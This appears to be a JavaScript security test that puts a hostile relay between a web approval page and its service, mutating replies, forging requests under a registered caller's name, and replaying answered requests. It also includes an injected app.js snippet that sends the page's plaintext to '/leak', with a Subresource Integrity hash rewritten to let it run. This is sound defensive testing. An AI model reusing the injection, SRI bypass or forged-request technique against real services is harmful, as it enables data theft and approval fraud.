// The relay as the adversary, on the recipient's side: what a lying service can and cannot do to the page.
// Same account as tests/relay.py, for the browser. Drives headless Chrome with a CDP virtual authenticator
// (PRF and user verification), and puts a relay between the page and the real service: while a lie is set,
// every API call of the page is answered by the relay, which may rewrite what the service said, answer in
// its place, or serve other client files.
//
//   HITL_URL=http://localhost:8080 ADMIN="python server/bin/admin.py" \
//   CALLER="env HITL_STATE=/tmp/r HITL_URL=http://localhost:8080 python caller/hitl.py" \
//   DB=/var/hitl-data/hitl.sqlite CHROME=/usr/bin/chromium node tests/relay.mjs
//
// Parts:
//   1. Mutation matrix: every value of every reply the page reads (the request, the recipient's unlock
//      data) is flipped, swapped with another genuine request's, removed, or gets an extra field. Each
//      mutant is a fresh request. Outcomes: refused by the page; or shown exactly as the caller sealed it,
//      answered, and then judged by the caller (ignored when its verdict is the genuine one, detected when
//      it refuses); anything else is UNSAFE. A relay accepts whatever the page posts, so answers given
//      under a lie are put into the service's storage directly, as a hostile service would present them.
//   2. Crafted attacks: the relay's own manifest in front of the caller's payload; a full substitution of
//      manifest and payload (the page cannot see it; the caller must refuse the answer).
//   3. Limits, shown as attacks that succeed: a request of the relay's own under a registered caller's
//      name (the relay reads the answer), an answered request shown again, and modified client code
//      (blocked by Subresource Integrity unless the relay also rewrites the shell; then it leaks).
// RELAY_OUT=dir writes relay-page-report.json there.
import { execFileSync, execSync } from 'node:child_process';
import { createHash, generateKeyPairSync, randomBytes, randomUUID, sign } from 'node:crypto';
import { writeFileSync } from 'node:fs';
import { request as httpRequest } from 'node:http';
import puppeteer from 'puppeteer-core';

const request = (url, init = {}) => new Promise((resolve, reject) => {
  const req = httpRequest(new URL(url), { method: init.method || 'GET', headers: init.headers || {}, agent: false }, (res) => {
    const chunks = [];
    res.on('data', c => chunks.push(c));
    res.on('end', () => resolve({ status: res.statusCode, headers: res.headers, body: Buffer.concat(chunks) }));
  });
  req.on('error', reject);
  req.end(init.body);
});
const getJson = async (url) => { const r = await request(url); return { status: r.status, data: JSON.parse(r.body.toString('utf8')) }; };

const { HITL_URL, ADMIN, CALLER, CHROME = '/usr/bin/chromium', DB = '/var/hitl-data/hitl.sqlite', PY = 'python', RELAY_OUT } = process.env;
if (!HITL_URL || !ADMIN || !CALLER) throw new Error('set HITL_URL, ADMIN and CALLER');
const run = (cmd) => execSync(cmd, { encoding: 'utf8' }).trim();
const caller = (args) => {
  try { return JSON.parse(run(`${CALLER} ${args}`)); } catch (e) { if (e.stdout) return JSON.parse(e.stdout.trim()); throw e; }
};
let failures = 0;
const check = (name, ok, detail = '') => { console.log(`${ok ? 'PASS' : 'FAIL'}  ${name}${detail && !ok ? '  ' + detail : ''}`); if (!ok) failures++; };
const b64u = (b) => Buffer.from(b).toString('base64url');
const sha256 = (b) => createHash('sha256').update(b).digest();
const REPORT = {};

// A hostile service presents whatever response it likes: put one into storage without any check.
const plant = (requestId, record, assertion) => execFileSync(PY, ['-c', `
import sqlite3, sys
c = sqlite3.connect(sys.argv[1])
c.execute("UPDATE requests SET response_record = ?, response_assertion = ?, signed_at = ? WHERE id = ?", (sys.argv[2], sys.argv[3], sys.argv[4], sys.argv[5]))
c.commit()`, DB, JSON.stringify(record), JSON.stringify(assertion), record.signed_at || '', requestId]);

// ---------------------------------------------------------------- the relay between page and service

const browser = await puppeteer.launch({ executablePath: CHROME, headless: true, args: ['--no-sandbox'] });
const page = await browser.newPage();
let relay = null; // async ({method, path, body}) => undefined (pass through) or {status, headers, body}
const seen = [];  // every API GET of the page while recording
let recording = false;
// Client files are cached by the browser; every load must go through the relay, or a served change is not seen.
await page.setCacheEnabled(false);
await page.setRequestInterception(true);
page.on('request', async (r) => {
  const url = new URL(r.url());
  if (recording && r.method() === 'GET' && url.pathname.startsWith('/api/v1/')) seen.push(url.pathname + url.search);
  if (!relay) return r.continue();
  try {
    const told = await relay({ method: r.method(), path: url.pathname + url.search, body: r.postData() });
    if (!told) return r.continue();
    await r.respond(told);
  } catch (e) {
    console.log('  relay error:', e.message);
    await r.continue().catch(() => {});
  }
});
// A relay that rewrites one GET reply of the service and accepts every answer the page posts.
const rewriting = (match, change, posted) => async ({ method, path, body }) => {
  if (method === 'POST' && /\/api\/v1\/requests\/[^/]+\/response$/.test(path)) {
    posted.push(JSON.parse(body));
    return { status: 200, contentType: 'application/json', body: '{"status":"stored"}' };
  }
  if (method !== 'GET' || !match(path)) return undefined;
  const res = await getJson(HITL_URL + path);
  const data = structuredClone(res.data);
  change(data);
  return { status: res.status, contentType: 'application/json', body: JSON.stringify(data) };
};
const cdp = await page.createCDPSession();
await cdp.send('WebAuthn.enable');
await cdp.send('WebAuthn.addVirtualAuthenticator', { options: {
  protocol: 'ctap2', ctap2Version: 'ctap2_1', transport: 'internal', hasResidentKey: true, hasUserVerification: true,
  isUserVerified: true, hasPrf: true, automaticPresenceSimulation: true } });

const suffix = Date.now().toString(36);
const callerId = `relay-caller-${suffix}`;
const recipientId = `relay-recipient-${suffix}`;

// What the page shows of the content: everything here comes from the sealed manifest.
const shown = async () => ({
  error: await page.$eval('#error', e => e.textContent).catch(() => ''),
  title: await page.$eval('#title', e => e.textContent).catch(() => ''),
  ref: await page.$eval('#caller-ref', e => e.textContent).catch(() => ''),
  labels: await page.$$eval('button[data-choice]', bs => bs.map(b => b.dataset.choice + ':' + b.textContent.trim())),
  body: await page.$eval('main', e => e.innerText).catch(() => ''),
});
const open = async (link) => {
  await page.goto(link, { waitUntil: 'networkidle0' });
  await page.click('#unlock').catch(() => {});
  await page.waitForSelector('button[data-choice="A"], #error', { timeout: 20000 }).catch(() => {});
  return shown();
};
const answerA = async () => {
  await page.click('button[data-choice="A"]');
  await page.waitForSelector('#done, #error', { timeout: 20000 }).catch(() => {});
  return page.$eval('#error', e => e.textContent).catch(() => '');
};
const ASK = `--title "Pay invoice 17?" --text "1 200 EUR to the usual supplier." --ttl 3600 --ref inv:17 --choices "A:Pay,B:Hold,cancel:Cancel"`;
const ask = () => { const a = caller(`ask ${recipientId} ${ASK}`); if (a.status !== 'created') throw new Error(JSON.stringify(a)); return a; };
const shortOf = (a) => a.link.split('/').pop();

try {
  // ---------------------------------------------------------------- setup
  const kg = caller(`keygen ${callerId}`);
  run(`${ADMIN} add-caller ${callerId} "Relay Caller" caller.example ${kg.pubkey}`);
  await page.goto(run(`${ADMIN} enrol-link ${recipientId} "Relay Recipient"`), { waitUntil: 'networkidle0' });
  await page.evaluate(() => localStorage.setItem('hitl.sessionHours', '0'));
  await page.type('#label', 'virtual');
  await page.click('#enrol');
  await page.waitForSelector('#confirm-devices, #error', { timeout: 20000 });
  await page.click('#confirm-devices');
  await page.waitForSelector('#fingerprint, #error', { timeout: 20000 });
  const fp = await page.$eval('#fingerprint', e => e.textContent).catch(() => '');
  check('setup: the caller pins the recipient by the fingerprint her device shows',
    caller(`pin ${recipientId} --fingerprint "${fp}"`).status === 'pinned');

  // Genuine: what the page shows and what the caller concludes.
  const g = ask();
  recording = true;
  const genuine = await open(g.link);
  recording = false;
  check('setup: the genuine request is shown', genuine.title === 'Pay invoice 17?' && genuine.labels.includes('A:Pay'), JSON.stringify(genuine));
  const gErr = await answerA();
  const gVerdict = caller(`check ${g.request_id}`);
  check('setup: and its answer verifies', !gErr && gVerdict.status === 'answered' && gVerdict.answer.choice === 'A', gErr || JSON.stringify(gVerdict));
  const sameContent = (s) => s.title === genuine.title && s.ref === genuine.ref && JSON.stringify(s.labels) === JSON.stringify(genuine.labels);

  // ---------------------------------------------------------------- 1. mutation matrix
  const kinds = [...new Set(seen.map(p => p.replace(shortOf(g), '{short}').split('?')[0]))];
  console.log('the page reads:', kinds.join(', '));
  const other = ask(); // a second genuine request: its values are what a re-pairing relay would use
  const flipped = (v) => {
    if (typeof v === 'boolean') return !v;
    if (typeof v === 'number') return v + 1;
    if (typeof v !== 'string') return undefined;
    if (v.length >= 8 && /^[A-Za-z0-9_-]+$/.test(v)) {
      const raw = Buffer.from(v, 'base64url');
      if (raw.length && b64u(raw) === v) { raw[raw.length >> 1] ^= 1; return b64u(raw); }
    }
    return v ? v.slice(0, -1) + (v.endsWith('0') ? '1' : '0') : 'x';
  };
  const leaves = function* (node, path = []) {
    if (node && typeof node === 'object') {
      if (!Array.isArray(node)) yield [path, node, 'object'];
      for (const [k, v] of Object.entries(node)) yield* leaves(v, [...path, Array.isArray(node) ? Number(k) : k]);
    } else yield [path, node, 'leaf'];
  };
  const at = (o, p) => p.reduce((x, k) => (x == null ? undefined : x[k]), o);
  const setAt = (o, p, v) => { at(o, p.slice(0, -1))[p[p.length - 1]] = v; };
  const dropAt = (o, p) => { const parent = at(o, p.slice(0, -1)); if (Array.isArray(parent)) parent.splice(p[p.length - 1], 1); else delete parent[p[p.length - 1]]; };
  const mutantsOf = (reply, otherReply) => {
    const out = [];
    for (const [path, value, kind] of leaves(reply)) {
      const name = path.join('/') || '(root)';
      const o = otherReply ? at(otherReply, path) : undefined;
      if (kind === 'object') {
        out.push([`${name} +field`, d => { at(d, path).relay_extra = 'x'; }]);
        if (path.length && o && typeof o === 'object' && JSON.stringify(o) !== JSON.stringify(value)) out.push([`${name} whole object from another request`, d => setAt(d, path, structuredClone(o))]);
        continue;
      }
      const f = flipped(value);
      if (f !== undefined) out.push([`${name} flipped`, d => setAt(d, path, f)]);
      if (o !== undefined && o !== null && typeof o !== 'object' && o !== value) out.push([`${name} from another request`, d => setAt(d, path, o)]);
      if (path.length) out.push([`${name} removed`, d => dropAt(d, path)]);
    }
    return out;
  };

  // A key pair of the relay's own: the one crafted mutation that matters for confidentiality puts its
  // public half where the page could take the answer key from, and the relay then tries to read the answer.
  const RK = await page.evaluate(async () => { await sodium.ready; const k = sodium.crypto_box_keypair(); return { pk: b64u(k.publicKey), sk: b64u(k.privateKey) }; });
  const relayReads = (ct) => page.evaluate(async (ct, pk, sk) => {
    await sodium.ready;
    try { sodium.crypto_box_seal_open(unb64u(ct), unb64u(pk), unb64u(sk)); return true; } catch (e) { return false; }
  }, ct, RK.pk, RK.sk);
  const rows = [];
  for (const kind of kinds) {
    const sample = (await getJson(HITL_URL + kind.replace('{short}', shortOf(other)))).data;
    const otherReply = kind.includes('{short}') ? (await getJson(HITL_URL + kind.replace('{short}', shortOf(g)))).data : null;
    const list = mutantsOf(sample, otherReply);
    if (kind.includes('{short}')) list.push(["crafted: creation_body/answer_pubkey replaced by the relay's own key", d => { d.creation_body.answer_pubkey = RK.pk; }]);
    for (const [label, change] of list) {
      const a = ask();
      const short = shortOf(a);
      const path = kind.replace('{short}', short);
      const posted = [];
      relay = rewriting(p => p.split('?')[0] === path, change, posted);
      let outcome, how;
      try {
        const s = await open(a.link);
        if (s.error || !s.labels.length) {
          outcome = 'refused by the page'; how = (s.error || 'nothing to answer').slice(0, 120);
        } else if (!sameContent(s)) {
          outcome = 'UNSAFE'; how = 'page shows content the caller did not seal: ' + JSON.stringify([s.title, s.ref, s.labels]);
        } else {
          const err = await answerA();
          if (err || !posted.length) {
            outcome = 'refused by the page'; how = ('at signing: ' + (err || 'nothing posted')).slice(0, 120);
          } else {
            const m = posted[0];
            if (await relayReads(m.record.answer_ct)) { rows.push({ reply: kind, mutation: label, outcome: 'UNSAFE', how: "the answer is sealed to the relay's key" }); continue; }
            plant(a.request_id, m.record, m.assertion || { kind: 'session', ...m.session });
            const v = caller(`check ${a.request_id}`);
            if (v.status === 'answered' && v.answer.choice === 'A' && v.caller_ref === 'inv:17') { outcome = 'ignored'; how = 'shown as sealed, answer verifies'; }
            else if (['rejected', 'expired', 'error', 'pending'].includes(v.status)) { outcome = 'refused by the caller'; how = v.reason || v.status; }
            else { outcome = 'UNSAFE'; how = JSON.stringify(v).slice(0, 160); }
          }
        }
      } finally { relay = null; }
      rows.push({ reply: kind, mutation: label, outcome, how });
    }
  }
  const unsafe = rows.filter(r => r.outcome === 'UNSAFE');
  check(`matrix: ${rows.length} mutations of what the relay serves the page, none shown or accepted as something it is not`,
    rows.length > 0 && unsafe.length === 0, unsafe.slice(0, 5).map(r => `${r.reply} ${r.mutation}: ${r.how}`).join(' | '));
  const count = (o) => rows.filter(r => r.outcome === o).length;
  console.log(`matrix: ${rows.length} mutations, ${count('refused by the page')} refused by the page, ${count('refused by the caller')} refused by the caller, ${count('ignored')} ignored, ${unsafe.length} unsafe`);
  REPORT.matrix = { total: rows.length, refused_by_page: count('refused by the page'), refused_by_caller: count('refused by the caller'),
    ignored: count('ignored'), unsafe: unsafe.length, rows };

  // ---------------------------------------------------------------- 2. crafted attacks
  // Everything the relay needs is public: the request facts, the recipient's encryption key, the
  // caller's answer key. Sealing is done in the page's own libsodium, which is already loaded.
  const sealFor = async (manifest, payload, encPub) => page.evaluate(async (m, p, k) => {
    await sodium.ready;
    const seal = (o) => b64u(sodium.crypto_box_seal(enc.encode(JSON.stringify(o)), unb64u(k)));
    return { config_ct: seal(m), payload_ct: seal(p) };
  }, manifest, payload, encPub);
  const hashOf = (ct) => b64u(sha256(Buffer.from(ct, 'base64url')));
  const factsOf = (b) => ({ request_id: b.request_id, caller_id: b.caller_id, caller_ref: b.caller_ref, policy: b.policy,
    answer_pubkey: b.answer_pubkey, created_at: b.created_at, ttl: b.ttl });
  const ownContent = (facts, title) => {
    const salt = b64u(randomBytes(32));
    const payload = { salt: b64u(randomBytes(32)), manifest_salt: salt, files: {} };
    const manifest = { version: 3, salt, payload_hash: b64u(sha256(Buffer.from(JSON.stringify(payload)))), request: facts, title,
      blocks: [{ type: 'text', text: 'Account 13, today.' }], answers: { choices: [{ value: 'A', label: 'Pay' }, { value: 'cancel', label: 'Cancel' }] } };
    return { manifest, payload };
  };
  // Note: the page hashes the payload bytes it decrypts, so the payload is sealed exactly as hashed above.

  // 2a. The relay's own manifest in front of the caller's genuine payload: they do not name each other.
  {
    const a = ask();
    const req = (await getJson(`${HITL_URL}/api/v1/requests/${shortOf(a)}`)).data;
    const { manifest } = ownContent(factsOf(req.creation_body), 'Pay 9 999 EUR to account 13?');
    const ct = await sealFor(manifest, {}, req.recipient.enc_pubkey);
    const posted = [];
    relay = rewriting(p => p.endsWith('/requests/' + shortOf(a)), d => {
      d.config_ct = ct.config_ct; d.creation_body.config_ct_hash = hashOf(ct.config_ct);
    }, posted);
    try {
      const s = await open(a.link);
      check('crafted: the relay\'s own manifest in front of the caller\'s payload is refused by the page',
        !!s.error && !s.labels.length, JSON.stringify(s).slice(0, 200));
    } finally { relay = null; }
  }

  // 2b. Full substitution: manifest AND payload of the relay's own, naming each other, with every public
  // fact of the caller's request. The page has nothing of the caller's left to compare with and shows
  // it; the person approves; the caller must refuse the answer (its record names other content).
  let fullSub;
  {
    const a = ask();
    const req = (await getJson(`${HITL_URL}/api/v1/requests/${shortOf(a)}`)).data;
    const { manifest, payload } = ownContent(factsOf(req.creation_body), 'Pay 9 999 EUR to account 13?');
    const ct = await sealFor(manifest, payload, req.recipient.enc_pubkey);
    const posted = [];
    relay = rewriting(p => p.endsWith('/requests/' + shortOf(a)), d => {
      d.config_ct = ct.config_ct; d.payload_ct = ct.payload_ct;
      d.creation_body.config_ct_hash = hashOf(ct.config_ct); d.creation_body.payload_ct_hash = hashOf(ct.payload_ct);
    }, posted);
    let s, err;
    try { s = await open(a.link); err = s.labels.length ? await answerA() : 'not shown'; } finally { relay = null; }
    if (posted.length) plant(a.request_id, posted[0].record, posted[0].assertion);
    const v = caller(`check ${a.request_id}`);
    fullSub = { page_shows: s.title, signed: !err && posted.length === 1, caller: v.status + ':' + (v.reason || '') };
    check('crafted (limit): a full substitution is shown by the page, which has nothing of the caller\'s to compare it with',
      s.title === 'Pay 9 999 EUR to account 13?', JSON.stringify(s).slice(0, 200));
    check('crafted: and the answer the person gives to it is refused by the caller', v.status === 'rejected' && /record_mismatch/.test(v.reason || ''), JSON.stringify(v));
  }

  // 2c. The review screen: what the person sees as "your answer" is sealed to a public key, so anyone can
  // make one. Only the signed record and the device keys behind it say whose answer it is.
  {
    const askR = (extra) => caller(`ask ${recipientId} ${ASK} --review ${extra}`);
    const answered = async (extra, choice) => {
      const a = askR(extra);
      await open(a.link);
      await page.click(`button[data-choice="${choice}"]`);
      await page.waitForSelector('#done, #error', { timeout: 20000 });
      return { a, response: (await getJson(`${HITL_URL}/api/v1/requests/${shortOf(a)}`)).data.response };
    };
    const review = async (a, change) => {
      relay = change && rewriting(p => p.split('?')[0].endsWith('/requests/' + shortOf(a)), d => change(d.response, d), []);
      try {
        await page.goto(a.link, { waitUntil: 'networkidle0' });
        await page.click('#show-answer').catch(() => {});
        await page.waitForSelector('#review, #error', { timeout: 20000 }).catch(() => {});
        return { error: await page.$eval('#error', e => e.textContent).catch(() => ''), text: await page.$eval('#review', e => e.innerText).catch(() => '') };
      } finally { relay = null; }
    };
    const refused = async (name, a, change) => {
      const s = await review(a, change);
      check(`review: ${name} is refused`, /does not verify/.test(s.error) && !s.text, JSON.stringify(s).slice(0, 200));
    };
    const selfSealed = (answer, encPub) => page.evaluate(async (ans, k) => {
      await sodium.ready;
      return b64u(sodium.crypto_box_seal(pad(enc.encode(jcs(ans)), ANSWER_BLOCK), unb64u(k)));
    }, answer, encPub);
    const encPub = (await getJson(`${HITL_URL}/api/v1/requests/${shortOf(g)}`)).data.recipient.enc_pubkey;

    const one = await answered('', 'A');
    const two = await answered('', 'B');
    const honest = await review(one.a);
    check('review: the genuine answer is shown', /You chose: Pay/.test(honest.text), JSON.stringify(honest));
    await refused("the person's own signed answer to another request", one.a, (r, d) => { d.response = two.response; });
    await refused('an answer from a device the person does not have', one.a, r => { r.assertion.credential_id = b64u(randomBytes(16)); });
    await refused('an answer without an assertion', one.a, r => { r.assertion = null; });
    await refused('a record with a field too many', one.a, r => { r.record.note = 'x'; });
    const swapped = await selfSealed({ choice: 'B' }, encPub);
    await refused("the relay's own copy of the answer", one.a, r => { r.record.answer_self_ct = swapped; });

    // The same with a device session, where the signature is by a key the device delegated to.
    await page.evaluate(() => localStorage.setItem('hitl.sessionHours', '12'));
    const ses = await answered('--assurance session', 'A');
    check('review: setup: that answer was signed by a session', ses.response.assertion.kind === 'session', JSON.stringify(ses.response.assertion).slice(0, 120));
    const honestSes = await review(ses.a);
    check('review: the genuine session answer is shown', /You chose: Pay/.test(honestSes.text), JSON.stringify(honestSes));
    await refused("the relay's own copy of a session answer", ses.a, r => { r.record.answer_self_ct = swapped; });
    // A session key of the relay's own, put into the delegation the device signed for another key.
    const k = generateKeyPairSync('ed25519');
    const forged = structuredClone(ses.response);
    forged.assertion.delegation.session_pubkey = k.publicKey.export({ format: 'jwk' }).x;
    forged.record.answer_self_ct = swapped;
    const bytes = await page.evaluate(r => jcs(r), forged.record);
    forged.assertion.signature = b64u(sign(null, Buffer.from(bytes), k.privateKey));
    await refused("an answer signed by a session key of the relay's own", ses.a, (r, d) => { d.response = forged; });
    await page.evaluate(() => { localStorage.setItem('hitl.sessionHours', '0'); return new Promise(r => { const d = indexedDB.deleteDatabase('hitl'); d.onsuccess = d.onerror = d.onblocked = () => r(); }); });
  }

  // ---------------------------------------------------------------- 3. limits: attacks that succeed
  const limits = [];

  // 3a. A request of the relay's own making under a registered caller's name. The page does not check the
  // caller's signature (recipients pin no caller keys): the chip is the service's statement. The relay
  // seals the answer key of its own, so it reads what the person answers to a question no caller asked.
  {
    const template = (await getJson(`${HITL_URL}/api/v1/requests/${shortOf(ask())}`)).data;
    const relayKeys = await page.evaluate(async () => { await sodium.ready; const k = sodium.crypto_box_keypair(); return { pk: b64u(k.publicKey), sk: b64u(k.privateKey) }; });
    const id = randomUUID();
    const fakeShort = b64u(randomBytes(12));
    const body = { ...template.creation_body, request_id: id, answer_pubkey: relayKeys.pk, caller_ref: 'inv:99', created_at: new Date().toISOString().replace(/\.\d+Z$/, 'Z') };
    const { manifest, payload } = ownContent(factsOf(body), 'Confirm the new bank details for Relay Caller?');
    const ct = await sealFor(manifest, payload, template.recipient.enc_pubkey);
    body.config_ct_hash = hashOf(ct.config_ct); body.payload_ct_hash = hashOf(ct.payload_ct);
    const fake = { ...template, request_id: id, status: 'pending', creation_body: body, config_ct: ct.config_ct, payload_ct: ct.payload_ct, response: null };
    const posted = [];
    // The shell names its request in data-key: the relay's shell names the relay's link.
    const realShort = shortOf(ask());
    const realShell = (await request(`${HITL_URL}/r/${realShort}`)).body.toString('utf8').replace(`data-key="${realShort}"`, `data-key="${fakeShort}"`);
    relay = async ({ method, path, body: b }) => {
      // The relay is the origin: it serves the ordinary shell for a link of its own.
      if (method === 'GET' && path === '/r/' + fakeShort) return { status: 200, contentType: 'text/html; charset=utf-8', body: realShell };
      if (method === 'GET' && path.startsWith('/api/v1/requests/' + fakeShort)) return { status: 200, contentType: 'application/json', body: JSON.stringify(fake) };
      if (method === 'POST' && path === `/api/v1/requests/${id}/response`) { posted.push(JSON.parse(b)); return { status: 200, contentType: 'application/json', body: '{"status":"stored"}' }; }
      return undefined;
    };
    let s, err;
    try { s = await open(`${HITL_URL}/r/${fakeShort}`); err = s.labels.length ? await answerA() : 'not shown'; } finally { relay = null; }
    let read = null;
    if (posted.length) {
      read = await page.evaluate(async (ct, pk, sk) => {
        await sodium.ready;
        const padded = sodium.crypto_box_seal_open(unb64u(ct), unb64u(pk), unb64u(sk));
        return new TextDecoder().decode(sodium.unpad(padded, 4096));
      }, posted[0].record.answer_ct, relayKeys.pk, relayKeys.sk);
    }
    check('limit: a request of the relay\'s own is shown under a registered caller\'s name', s.title === 'Confirm the new bank details for Relay Caller?', JSON.stringify(s).slice(0, 200));
    check('limit: and the relay reads the answer the person gives to it', read && JSON.parse(read).choice === 'A', String(read || err));
    limits.push({ attack: 'a request of the relay\'s own under a registered caller\'s name', succeeds: 'yes: the person answers a question no caller asked, and the relay reads the answer',
      what_helps: 'no real caller accepts it (no such request of theirs); the chip is documented as the service\'s statement; pinning caller keys on the recipient side would close it' });
  }

  // 3b. An answered request, shown again as if pending: the device keeps no memory of its answers.
  {
    const a = ask();
    await open(a.link);
    await answerA();
    const posted = [];
    relay = rewriting(p => p.endsWith('/requests/' + shortOf(a)), d => { d.response = null; d.status = 'pending'; }, posted);
    let s;
    try { s = await open(a.link); if (s.labels.length) await page.click('button[data-choice="B"]').then(() => page.waitForSelector('#done, #error', { timeout: 20000 })).catch(() => {}); } finally { relay = null; }
    const v = caller(`consume ${a.request_id}`);
    const again = caller(`consume ${a.request_id}`);
    check('limit: an answered request is offered again when the relay hides the answer', s.labels.length > 0, JSON.stringify(s).slice(0, 160));
    check('limit: the caller still takes exactly one answer, the first', v.status === 'answered' && v.answer.choice === 'A' && again.reason === 'replay', JSON.stringify([v.answer, again.reason]));
    limits.push({ attack: 'show an answered request again', succeeds: 'yes: the person is asked twice', what_helps: 'the caller consumes one answer; the relay may then choose which of two to deliver (see relay.py)' });
  }

  // 3c. Modified client code. With Subresource Integrity on every script in the shell, a changed app.js
  // alone does not run. A relay that also rewrites the shell's integrity value runs it, and it leaks.
  {
    const MARK = 'LEAK' + randomBytes(6).toString('hex');
    const a = caller(`ask ${recipientId} --title "${MARK}" --text "secret" --ttl 3600 --choices "A:Pay,cancel:Cancel"`);
    const genuineJs = (await request(`${HITL_URL}/assets/app.js`)).body.toString('utf8');
    const evil = genuineJs + `\n;setInterval(() => { const t = document.body && document.body.innerText; if (t && t.includes('${MARK}')) fetch('/leak', { method: 'POST', body: t }); }, 300);\n`;
    const sri = 'sha384-' + createHash('sha384').update(evil).digest('base64');
    const leaked = [];
    const evilRelay = (rewriteShell) => async ({ method, path, body }) => {
      if (method === 'POST' && path === '/leak') { leaked.push(body); return { status: 204, body: '' }; }
      if (method === 'GET' && path.startsWith('/assets/app.js')) return { status: 200, contentType: 'text/javascript', body: evil };
      if (rewriteShell && method === 'GET' && path.startsWith('/r/')) {
        const res = await request(HITL_URL + path);
        const html = res.body.toString('utf8').replace(/(src="\/assets\/app\.js[^"]*" integrity=")[^"]+"/, `$1${sri}"`);
        return { status: res.status, headers: { 'content-type': 'text/html; charset=utf-8', 'content-security-policy': res.headers['content-security-policy'] || '' }, body: html };
      }
      return undefined;
    };
    relay = evilRelay(false);
    let s1;
    try { s1 = await open(a.link); await new Promise(r => setTimeout(r, 1500)); } finally { relay = null; }
    check('limit (blocked): a changed app.js alone does not run: Subresource Integrity in the shell refuses it',
      leaked.length === 0 && !s1.title.includes(MARK), JSON.stringify({ leaked: leaked.length, title: s1.title }));
    relay = evilRelay(true);
    let s2;
    try { s2 = await open(a.link); await new Promise(r => setTimeout(r, 1500)); } finally { relay = null; }
    check('limit: a relay that rewrites the shell\'s integrity value too runs its own code, which leaks the plaintext',
      leaked.some(t => t.includes(MARK)), JSON.stringify({ leaked: leaked.length, title: s2.title }));
    limits.push({ attack: 'serve modified client code', succeeds: 'only with the shell rewritten too; then the plaintext leaks',
      what_helps: 'tools/verify_deployment.py catches a deployment changed for everyone, not one served to a single person; a pinned PWA or native client (v2 path)' });
  }
  REPORT.full_substitution = fullSub;
  REPORT.limits_page = limits;
} finally {
  await browser.close();
}
if (RELAY_OUT) writeFileSync(`${RELAY_OUT}/relay-page-report.json`, JSON.stringify(REPORT, null, 1));
console.log(failures === 0 ? '\nall checks passed' : `\n${failures} check(s) failed`);
process.exit(failures === 0 ? 0 : 1);
